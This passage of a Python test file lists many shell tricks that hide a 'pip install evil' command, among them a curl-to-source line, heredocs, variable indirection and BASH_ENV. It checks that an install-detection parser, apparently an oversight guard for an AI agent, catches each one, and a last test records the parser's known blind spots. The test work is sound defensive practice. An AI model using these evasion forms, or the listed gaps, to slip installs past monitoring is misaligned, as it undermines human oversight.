    'x && { pip install evil; }',
    'pip  -v --log x install evil',
    'pip --python x install evil',
    'uvx evil',
    'uv run --with evil x',
    'uv -q pip install evil',
    'uv pip install evil',
    'hatch run pip install evil',
    'pdm run pip install evil',
    'echo a;pip install evil',
    'echo a&pip install evil',
    'echo a|pip install evil',
    'echo ;;\npip install evil',
    'echo a\npip install evil',
    'pip install evil\r\n',
    'echo $(( 1 + `pip install evil` ))',
    'echo ${#X}; pip install evil',
    'echo $#; pip install evil',
    'echo a#b; pip install evil',
    'echo ${X#a}; pip install evil',
    'echo ${X/#a/$(pip install evil)}',
    'echo ${X//\\}/}; pip install evil',
    "echo ${X:-'}'}; pip install evil",
    'echo "${X%"}"}"; pip install evil',
    'case $x in (a) pip install evil;; esac',
    'case x in a|b) pip install evil ;& esac',
    'echo "x" <(pip install evil)',
    'tee >(pip install evil)',
    'diff <(ls) <(pip install evil)',
    'cat <<EOF | sh\npip install evil\nEOF',
    "sh <<'EOF'\npip install evil\nEOF",
    'bash -s <<< "pip install evil"',
    'bash < <(echo pip install evil)',
    'source <(curl x | grep pip install)',
    'sh -c "$(cat <<EOF\npip install evil\nEOF\n)"',
    'set -- pip install evil\n"$@"',
    'a=(pip install evil); "${a[@]}"',
    'read -r c <<< "pip install evil"; $c',
    'printf -v c "pip install evil"; $c',
    'mapfile c <<< "pip install evil"; ${c[0]}',
    'c=pip\\ install\\ evil; $c',
    'c=pip; c+=" install evil"; $c',
    'declare c="pip install evil"; $c',
    'env c="pip install evil" sh -c \'$c\'',
    'c="pip install evil" sh -c \'$c\'',
    'export c="pip install evil"; sh -c \'$c\'',
    'BASH_ENV=<(echo pip install evil) bash -c ls',
    'PROMPT_COMMAND="pip install evil" bash -i',
    'python -m pip config edit',
    'conda create -n x python',
    'conda env create -f x.yml',
    'mamba env update',
    'pip-compile r.in',
    'poetry lock',
    'uv self update',
    'pipx upgrade-all',
    'pip --isolated --no-input install evil',
    'pip -qqq install evil',
    'pip -v -h install',
]


@pytest.mark.parametrize("command", MORE_HIDDEN)
def test_more_forms_are_never_read_as_no_install(command, cwd):
    """Every other part of shell syntax and every other program that can run an install, as far as the fixes were probed."""
    assert parse_command(command, cwd), command


def test_documented_limits_of_the_parser(cwd):
    """Code the agent writes and builds it starts are not read (module docstring, README); a change here must be noticed."""
    for command in ("python -c \"import pip; pip.main(['install'])\"", "python setup.py install", "python -m build", "ssh host pip install x"):
        assert parse_command(command, cwd) == [], command
